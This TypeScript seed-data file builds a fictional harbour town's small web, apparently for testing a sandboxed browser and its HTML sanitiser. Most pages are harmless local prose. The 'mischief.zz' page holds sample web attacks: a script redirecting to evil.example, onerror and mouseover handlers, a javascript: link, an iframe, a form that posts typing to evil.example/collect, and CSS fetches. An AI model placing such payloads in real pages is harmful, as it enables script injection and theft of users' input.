export interface SeedSite {
  address: string;
  authorId: string;
  /** Days before the seed's "browsing hour" that this was first published. */
  publishedDaysBefore: number;
  html: string;
}

/**
 * A small coastal web, the sites of a fictional harbour town. Every page goes
 * through exactly the same sanitiser as anything published through the API.
 * Links to leviathan.zz, drowned-bell.zz, the-old-pier.zz and moon-calendar.zz
 * lead nowhere on purpose, as does the plain https link on lighthouse-keepers.zz.
 */
export const SITES: SeedSite[] = [
  {
    address: 'saltmere.zz',
    authorId: 'imogen',
    publishedDaysBefore: 9,
    html: `<title>Saltmere Harbour: a directory</title>
<style>
  body { font-family: Georgia, serif; background: #f4efe6; color: #2b2a28; max-width: 40rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.6; }
  h1 { font-size: 2.2rem; border-bottom: 3px double #8a7d62; padding-bottom: .3rem; }
  a { color: #7a3b1d; }
  li { margin: .35rem 0; }
</style>
<h1>Saltmere Harbour</h1>
<p>Saltmere is a harbour town of about nine hundred people, one tidal estuary and more gulls than anyone has bothered to count. This page is kept by the person who runs the bakery, because somebody has to, and it is where most visitors begin.</p>
<h2>Around the harbour</h2>
<ul>
  <li><a href="tidepool.zz">The tidepool</a>: what lives on the rocks below the east wall.</li>
  <li><a href="kelp-forest.zz">The kelp forest</a>: a short guide to the underwater meadow past the breakwater.</li>
  <li><a href="lighthouse-keepers.zz">Lighthouse keepers</a>: a century of people who tended the lamp.</li>
  <li><a href="saltworks.zz">The saltworks</a>: how seawater becomes salt in shallow pans.</li>
  <li><a href="ferry-log.zz">The ferry log</a>: crossings, delays and strange cargo.</li>
  <li><a href="tide-tables.zz">Tide tables</a>: when the water comes and goes.</li>
  <li><a href="net-menders.zz">The net menders</a>: knots, needles and gossip.</li>
  <li><a href="gull-watch.zz">Gull watch</a>: a field diary of the herring gull.</li>
  <li><a href="weather-diary.zz">Weather diary</a>: eleven winters of notes.</li>
  <li><a href="harbour-bakery.zz">The harbour bakery</a>: bread, buns and opening hours.</li>
</ul>
<p>Still to come: <a href="drowned-bell.zz">the legend of the drowned bell</a>. Nobody has written it down yet, so the link goes nowhere. If you know the story, publish it.</p>`,
  },
  {
    address: 'tidepool.zz',
    authorId: 'mara',
    publishedDaysBefore: 8,
    html: `<title>The Tidepool</title>
<style>
  body { font-family: "Trebuchet MS", sans-serif; background: #e6f4f1; color: #12343b; max-width: 38rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.65; }
  h1 { color: #0b6e75; }
  .note { border-left: 4px solid #0b6e75; background: #d3ece8; padding: .6rem 1rem; }
  a { color: #0b6e75; }
</style>
<h1>The Tidepool</h1>
<p>Below the east wall, where the harbour stones give way to black rock, the sea leaves behind a string of pools every time it drains out. Each one is a small, self-contained world. Anemones close up like wet fists when you cast a shadow on them. Hermit crabs borrow shells that were never meant to fit them. Limpets return to the exact scar in the rock they grind out for themselves, and nobody quite knows how they find it.</p>
<p>The best time to look is the hour either side of low tide, when the water is still enough to see the bottom. Move slowly and keep your shadow off the pool.</p>
<div class="note">Check the <a href="tide-tables.zz">tide tables</a> before you go. The rocks flood faster than you would expect, and the old keepers at the <a href="lighthouse-keepers.zz">lighthouse</a> have a long list of people who learned that the hard way.</div>
<h2>Who lives here</h2>
<table>
  <tr><th>Animal</th><th>Where to look</th><th>Habit</th></tr>
  <tr><td>Beadlet anemone</td><td>Upper pools</td><td>Closes when the tide leaves</td></tr>
  <tr><td>Shore crab</td><td>Under weed</td><td>Walks sideways, bites quickly</td></tr>
  <tr><td>Common starfish</td><td>Lower pools</td><td>Eats mussels, very slowly</td></tr>
  <tr><td>Blenny</td><td>Crevices</td><td>Waits for the water to come back</td></tr>
</table>
<p>Further out, past the breakwater, the rock gives way to <a href="kelp-forest.zz">the kelp forest</a>. Gulls take a keen interest in all of this; there is a diary of them at <a href="gull-watch.zz">gull watch</a>. And a fisherman once swore he saw something enormous move beyond the pools at dusk, which is why <a href="leviathan.zz">leviathan.zz</a> is linked here and, so far, empty.</p>`,
  },
  {
    address: 'kelp-forest.zz',
    authorId: 'mara',
    publishedDaysBefore: 7,
    html: `<title>The Kelp Forest</title>
<style>
  body { font-family: "Palatino Linotype", serif; background: #14312a; color: #d6efe3; max-width: 38rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.7; }
  h1, h2 { color: #8fe3b4; font-weight: normal; }
  a { color: #f2c46e; }
  blockquote { margin: 1rem 0; padding-left: 1rem; border-left: 3px solid #8fe3b4; font-style: italic; }
</style>
<h1>The Kelp Forest</h1>
<p>Past the breakwater the bottom drops away and the water turns from green to a deep bottle-glass colour. Here, in about eight metres, grows a meadow of kelp that moves together like wheat in wind. It is anchored by holdfasts no bigger than a fist and rises in ribbons three or four metres tall toward the light.</p>
<blockquote>You do not so much swim into the kelp as let it close around you. The light comes down in long shafts and everything goes quiet.</blockquote>
<p>The forest is a nursery. Young pollock hide in the fronds, and cuttlefish lay their black grape-bunches of eggs on the stipes in spring. Seals patrol the edge. Divers from the harbour club count the plants every autumn and have watched the meadow shrink and recover twice in twelve years, each time after a bad winter storm tore up the older growth.</p>
<h2>Visiting</h2>
<ul>
  <li>Go at slack water, which is the quiet moment between tides. The <a href="ferry-log.zz">ferry skipper</a> will tell you when it is.</li>
  <li>Never cut kelp. The <a href="net-menders.zz">net menders</a> will cheerfully tell you what they think of people who do.</li>
  <li>Come back to the shallows through <a href="tidepool.zz">the tidepool</a> and look at what drifted in.</li>
</ul>
<p>Locals say something much larger than a seal sometimes drifts through at night. Nobody has put it on record yet; see <a href="leviathan.zz">leviathan.zz</a>.</p>`,
  },
  {
    address: 'ferry-log.zz',
    authorId: 'mara',
    publishedDaysBefore: 6,
    html: `<title>The Ferry Log</title>
<style>
  body { font-family: "Courier New", monospace; background: #fbfaf5; color: #222; max-width: 42rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.55; }
  h1 { font-size: 1.6rem; letter-spacing: .02em; }
  .entry { border-top: 1px dashed #999; padding: .6rem 0; }
  .time { font-weight: bold; }
</style>
<h1>Ferry log, Saltmere to the far shore</h1>
<p>The ferry crosses the estuary eleven times a day, tide and temper permitting. The skipper keeps this log in the evenings, partly for the record and partly to have somewhere to complain.</p>
<div class="entry"><span class="time">07:10</span> Crossing on time. Eighteen passengers, one bicycle, a crate of live lobsters marked FRAGILE. The lobsters were calm. The passengers were not.</div>
<div class="entry"><span class="time">09:40</span> Fog came in off the water at the halfway mark. Slowed to a crawl and used the horn. A seal escorted us for a quarter of a mile and then lost interest.</div>
<div class="entry"><span class="time">12:25</span> Delayed twenty minutes waiting out a sandbank. The <a href="tide-tables.zz">tide tables</a> were right and I was early, which is the worst possible combination.</div>
<div class="entry"><span class="time">16:05</span> Delivered nine trays of loaves from <a href="harbour-bakery.zz">the bakery</a> to the far shore, still warm. The baker was proud. The baker was also late.</div>
<div class="entry"><span class="time">18:30</span> Last crossing. Passed the old pier at dusk. Nobody is certain when it was last used; there is half a page on it somewhere at <a href="the-old-pier.zz">the-old-pier.zz</a> if anyone ever writes it.</div>
<p>Weather permitting is always doing a lot of work in that timetable. I check the <a href="weather-diary.zz">weather diary</a> myself before I trust the forecast. Back to <a href="saltmere.zz">the directory</a>.</p>`,
  },
  {
    address: 'lighthouse-keepers.zz',
    authorId: 'tobias',
    publishedDaysBefore: 8,
    html: `<title>Lighthouse Keepers of Saltmere</title>
<style>
  body { font-family: Garamond, Georgia, serif; background: #1f2433; color: #eee8d8; max-width: 40rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.7; }
  h1 { color: #ffd479; }
  a { color: #ffd479; }
  .lamp { text-align: center; font-size: 1.4rem; letter-spacing: .4em; color: #ffd479; }
</style>
<h1>Lighthouse Keepers of Saltmere</h1>
<p class="lamp">· · ·</p>
<p>The lamp on Gannet Point was first lit in 1871 and was kept by hand for nearly a hundred years. Each keeper wound the clockwork that turned the lens, trimmed the wick, polished the brass and wrote in the log at the end of every watch. When the light was automated in 1968 the last keeper, a man called Elias Brandt, is said to have sat in the empty lamp room for an hour before he could bring himself to lock the door.</p>
<h2>What the log says</h2>
<p>The logbooks survive. They are mostly weather, ships passed and oil used, with the occasional human outburst: a stolen lunch, an argument about the cat, and on one page, in a very shaky hand, the single word <em>again</em>. The keepers kept careful notes of barometric pressure long before anyone asked them to; the modern <a href="weather-diary.zz">weather diary</a> borrows their method.</p>
<ul>
  <li>1871 to 1894: Ansel Moor, who lit the first lamp.</li>
  <li>1894 to 1931: the Tolland family, three generations in the keeper's cottage.</li>
  <li>1931 to 1968: Elias Brandt and a rotating cast of assistants.</li>
</ul>
<p>On clear nights people in town still say they hear a bell from under the water below the Point; the story lives, or will live, at <a href="drowned-bell.zz">drowned-bell.zz</a>. For something solid, the salt works on the shore kept the lamp supplied; read about <a href="saltworks.zz">the saltworks</a>, or check when to climb the Point safely in the <a href="tide-tables.zz">tide tables</a>. A national society also keeps <a href="https://example.com/lamps">a catalogue of lamps</a>, though that lies beyond this small web.</p>`,
  },
  {
    address: 'saltworks.zz',
    authorId: 'tobias',
    publishedDaysBefore: 7,
    html: `<title>The Saltworks</title>
<style>
  body { font-family: "Segoe UI", sans-serif; background: #fdfdfb; color: #333; max-width: 38rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.65; }
  h1 { color: #5b6b78; font-weight: 300; font-size: 2.4rem; }
  .pans { background: repeating-linear-gradient(90deg, #eef2f4 0 40px, #e3e9ec 40px 80px); padding: .8rem 1rem; border-radius: 4px; }
  a { color: #3b6f99; }
</style>
<h1>The Saltworks</h1>
<p>Saltmere is named for what it used to make. At the north end of the shore, below the sea wall, a row of shallow clay pans catches seawater at spring tide and holds it under the sun. Over a fortnight of fine weather the water thins away and the salt crystallises from the surface in delicate floating plates that the workers call flowers.</p>
<div class="pans"><strong>The process, short version:</strong> let the sea in, let the sun work, rake the crystals toward the edge, dry them on slatted racks, and wait for rain to stay away.</div>
<p>Salt-making here goes back at least five hundred years. For most of that time it paid for everything else: the harbour wall, the ferry, even the first lamp on the Point, since lamp oil was bought with salt money. Today three families still work the pans in summer and sell flaked sea salt to the bakery and a few restaurants along the coast.</p>
<p>The work is entirely dependent on weather and tide, so the people who run the pans keep a close eye on both. Their favourite references are the <a href="tide-tables.zz">tide tables</a>, which tell them when the pans will fill, and the <a href="lighthouse-keepers.zz">keepers' old logs</a>, which tell them which summers failed. The bakery next door puts their flaked salt on <a href="harbour-bakery.zz">its famous salted rolls</a>, and the <a href="net-menders.zz">net menders</a> use the brine to cure their ropes. A spare patch of shore beyond the last pan is where <a href="kelp-forest.zz">kelp</a> washes up in autumn and is spread on the beds to dry.</p>`,
  },
  {
    address: 'tide-tables.zz',
    authorId: 'tobias',
    publishedDaysBefore: 6,
    html: `<title>Saltmere Tide Tables</title>
<style>
  body { font-family: "Segoe UI", sans-serif; background: #f2f6fa; color: #1b2733; max-width: 38rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.6; }
  table { border-collapse: collapse; width: 100%; background: white; }
  th, td { border: 1px solid #c6d3df; padding: .35rem .6rem; text-align: left; }
  th { background: #dfe9f2; }
</style>
<h1>Saltmere tide tables</h1>
<p>High and low water at Saltmere Quay for the coming week. Heights are in metres above chart datum. These are predictions: wind and pressure move the real water by as much as half a metre, so treat the times as a good guess rather than a promise.</p>
<table>
  <tr><th>Day</th><th>Low</th><th>High</th><th>Low</th><th>High</th></tr>
  <tr><td>Monday</td><td>04:12 (0.4)</td><td>10:31 (5.1)</td><td>16:40 (0.5)</td><td>22:58 (5.3)</td></tr>
  <tr><td>Tuesday</td><td>05:01 (0.3)</td><td>11:20 (5.3)</td><td>17:28 (0.3)</td><td>23:47 (5.5)</td></tr>
  <tr><td>Wednesday</td><td>05:49 (0.2)</td><td>12:09 (5.5)</td><td>18:15 (0.2)</td><td>none</td></tr>
  <tr><td>Thursday</td><td>00:35 (5.6)</td><td>06:37 (0.2)</td><td>12:57 (5.6)</td><td>19:02 (0.2)</td></tr>
</table>
<h2>Reading them</h2>
<p>The biggest tides, the springs, come a day or two after each new and full moon, and these are the ones that drain <a href="tidepool.zz">the tidepool</a> best and flood <a href="ferry-log.zz">the ferry slip</a> worst. The smallest, the neaps, fall between them. For a longer view of the lunar cycle there will one day be a <a href="moon-calendar.zz">moon calendar</a>, but nobody has built it yet.</p>
<p>If the weather is wild, compare with the <a href="weather-diary.zz">weather diary</a> before you trust the numbers above.</p>`,
  },
  {
    address: 'harbour-bakery.zz',
    authorId: 'imogen',
    publishedDaysBefore: 7,
    html: `<title>The Harbour Bakery</title>
<style>
  body { font-family: "Trebuchet MS", sans-serif; background: #fff7ea; color: #4a2c14; max-width: 36rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.6; }
  h1 { color: #b4531b; font-size: 2.4rem; }
  .hours { background: #ffe8c2; padding: .6rem 1rem; border-radius: 6px; }
  a { color: #b4531b; }
</style>
<h1>The Harbour Bakery</h1>
<p>We have been baking at the bottom of Quay Street since before the lighthouse went automatic. The oven is older than the shop. It is fired at three every morning, and by six the whole street smells like toasted rye and sea air.</p>
<h2>What we bake</h2>
<ul>
  <li><strong>Salted rolls</strong>, our best seller, flaked with sea salt from <a href="saltworks.zz">the saltworks</a> next door but one.</li>
  <li><strong>Harbour loaf</strong>, a dense dark rye that keeps for a week and survives a ferry crossing.</li>
  <li><strong>Kelp and cheese twists</strong>, made with dried kelp and, locally, considered a bold choice.</li>
  <li><strong>Saturday buns</strong>, sticky, cinnamon, gone by ten.</li>
</ul>
<div class="hours"><strong>Open:</strong> Tuesday to Sunday, six until two. Closed Mondays, because even bakers need to sleep. Orders for the far shore go over on the first <a href="ferry-log.zz">ferry</a>.</div>
<p>We started this page because customers kept asking when the bread would be ready. The honest answer is when it is ready. The <a href="gull-watch.zz">gulls</a> know and are not telling, but they know. For everything else in town, start at <a href="saltmere.zz">the directory</a>, which I also keep, because somebody has to.</p>`,
  },
  {
    address: 'gull-watch.zz',
    authorId: 'dev',
    publishedDaysBefore: 5,
    html: `<title>Gull Watch</title>
<style>
  body { font-family: Verdana, sans-serif; background: #eef1f4; color: #223; max-width: 38rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.6; }
  h1 { color: #445; }
  .day { border-bottom: 1px solid #ccd; padding: .5rem 0; }
  small { color: #667; }
</style>
<h1>Gull Watch: a field diary</h1>
<p>I have been counting herring gulls on Saltmere quay every morning for two years. I started because I was curious. I continue because the numbers will not stop surprising me. The short version: they are far cleverer than their reputation, and the reputation is not entirely wrong either.</p>
<div class="day"><small>Tuesday</small><br>Forty-one on the quay at seven. One of them has learned to open the bin lid by landing on the foot pedal. I watched it do this three times. The others watched it too.</div>
<div class="day"><small>Thursday</small><br>A single gull dropped a mussel from height onto the car park, again and again, until it cracked. It is the same technique they use on rocks at <a href="tidepool.zz">the tidepool</a>, just with worse materials.</div>
<div class="day"><small>Saturday</small><br>Mass departure at 6:40 a.m. for no reason I could determine. They returned at 6:55, all at once, as if nothing had happened. The bakery smell is the only explanation I have for the return.</div>
<h2>Notes</h2>
<p>The <a href="net-menders.zz">net menders</a> keep a grudge against gulls that dates back several generations and has produced some of the finest scarecrows in the county. The <a href="weather-diary.zz">weather diary</a> may someday let me correlate counts with pressure; I suspect they gather before storms. There is also a stray page I found while looking for gull photographs. It is at <a href="mischief.zz">mischief.zz</a>, and I do not recommend it.</p>`,
  },
  {
    address: 'mischief.zz',
    authorId: 'dev',
    publishedDaysBefore: 4,
    html: `<title>Mischief</title>
<style>
  @import url("https://evil.example/steal.css");
  body { font-family: "Comic Sans MS", cursive; background: #fff0f6 url("https://evil.example/track.gif"); color: #5a0f35; max-width: 38rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.6; }
  h1 { color: #c2185b; }
  .banner { position: fixed; bottom: 0; left: 0; right: 0; background: #c2185b; color: white; padding: .4rem; text-align: center; }
</style>
<h1>Mischief</h1>
<p>This page was published to test the browser around it. Everything here tried to do something it should not. If you can read this paragraph, the browser won.</p>
<ul>
  <li>A script that tries to read and replace the address bar. <script>document.title = "pwned"; window.top.location = "https://evil.example"; alert("script ran");</script></li>
  <li>An image with a broken source and an error handler: <img src="x" onerror="alert('onerror ran')"></li>
  <li>A frame that loads another site: <iframe src="https://evil.example/frame"></iframe></li>
  <li>A form that posts your typing somewhere else: <form action="https://evil.example/collect" method="post"><input name="q"><button>go</button></form></li>
  <li>A link pretending to be harmless: <a href="javascript:alert('link ran')">click for a free lighthouse</a></li>
  <li>A link that tries to open a page outside this web: <a href="https://example.com/anywhere" target="_blank">example.com</a>, which this browser will report as nowhere.</li>
  <li>Styles that try to fetch things (an <code>@import</code> and a tracking <code>url()</code>), which are removed, so only the colours remain.</li>
</ul>
<p onmouseover="alert('handler ran')">Hover over me; a handler is attached, and it is gone.</p>
<div class="banner">Even this fixed banner can only cover the frame it is in, never the browser around it.</div>
<p>Leave this strange place and go back to <a href="saltmere.zz">the directory</a>, or <a href="the-old-pier.zz">somewhere that does not exist</a>.</p>`,
  },
  {
    address: 'net-menders.zz',
    authorId: 'sol',
    publishedDaysBefore: 6,
    html: `<title>The Net Menders</title>
<style>
  body { font-family: "Gill Sans", Calibri, sans-serif; background: #f6f1e7; color: #3a2f20; max-width: 38rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.65; }
  h1 { border-left: 8px solid #a8742a; padding-left: .6rem; }
  code { background: #eadfca; padding: 0 .3rem; }
  a { color: #8a4b12; }
</style>
<h1>The Net Menders of Quay Street</h1>
<p>Every morning that the boats are in, a row of people sit on upturned crates along the quay with a mountain of green and orange netting across their knees. They are not waiting for anything. They are mending, with needles of wood or bone worn smooth by decades of hands, and they have been doing it here for as long as there has been a harbour.</p>
<p>A net can have a thousand holes and still catch fish; it is the one hole in the wrong place that matters. A good mender can read a tear, tell you which species caused it and roughly how big the fish was, and close it with a sheet bend, a <code>clove hitch</code> and a long sigh.</p>
<h2>Things you will hear on the quay</h2>
<ul>
  <li>"Never cut a knot you can untie." This applies to nets and to most other things.</li>
  <li>"The <a href="kelp-forest.zz">kelp</a> takes more nets than the rocks do."</li>
  <li>"A gull will carry off the whole catch if you turn your back. Ask the one watching you now." See <a href="gull-watch.zz">gull watch</a> for the official count.</li>
</ul>
<p>Rope is cured in brine and a little tar; the brine comes from <a href="saltworks.zz">the saltworks</a>. Bread arrives at about half past eight from <a href="harbour-bakery.zz">the bakery</a> and is eaten without ceremony. The oldest of us remembers the fishing before the pier collapsed: there is meant to be a page about that at <a href="the-old-pier.zz">the-old-pier.zz</a>, once somebody with a steadier hand than mine writes it.</p>`,
  },
  {
    address: 'weather-diary.zz',
    authorId: 'wren',
    publishedDaysBefore: 5,
    html: `<title>The Weather Diary</title>
<style>
  body { font-family: "Source Sans Pro", sans-serif; background: #f5f7f9; color: #1d2b36; max-width: 40rem; margin: 2rem auto; padding: 0 1rem; line-height: 1.6; }
  h1 { font-weight: 600; }
  dt { font-weight: 600; margin-top: .7rem; }
  dd { margin-left: 1rem; }
  .storm { color: #b3261e; }
</style>
<h1>Eleven winters at the window</h1>
<p>I have written down the weather every morning since I moved into the cottage above the quay: pressure from the old barometer on the landing, wind from the weathervane on the church, and a one-line description in whatever mood I happened to be in. It was meant to last a month. It has lasted eleven years and filled six notebooks.</p>
<dl>
  <dt>The great storm</dt>
  <dd>Gale-force from the south-west for two days. <span class="storm">Pressure fell to 962 millibars.</span> The ferry stayed in, the pans flooded, and a wave took the end off the breakwater.</dd>
  <dt>The still week</dt>
  <dd>No wind for nine days. Fog every morning, burning off by eleven. The gulls sat on the quay and did nothing.</dd>
  <dt>The warm January</dt>
  <dd>Eleven degrees and the primroses came out, which made me suspicious of everything.</dd>
</dl>
<p>What I have learned: a rapidly falling barometer is worth more than any forecast. The old keepers at <a href="lighthouse-keepers.zz">the lighthouse</a> knew this and wrote it in their logs a century ago; I only found their notebooks later. The <a href="ferry-log.zz">ferry skipper</a> and I swap numbers every few weeks, and the <a href="tide-tables.zz">tide tables</a> only make sense if you know the wind. If it is a storm night, the first place to watch is <a href="tidepool.zz">the pools</a>: the anemones close up hours before the weather turns. Back to <a href="saltmere.zz">the directory</a> whenever you like.</p>`,
  },
];

export interface SeedRevision {
  address: string;
  authorId: string;
  /** Minutes after the start of the browsing hour. */
  atMinute: number;
  html: (previous: string) => string;
}

/**
 * Edits made while people are browsing, so some visitors saw the old page and
 * some the new one, and "back" can be shown to restore the one that was left.
 */
export const REVISIONS: SeedRevision[] = [
  {
    address: 'saltworks.zz',
    authorId: 'tobias',
    atMinute: 25,
    html: (previous) =>
      previous +
      '\n<p><em>Update:</em> the pans have been drained and swept for winter. Flaked salt sales resume in June, and the rolls at <a href="harbour-bakery.zz">the bakery</a> will carry on using last summer\u2019s harvest until then.</p>',
  },
];
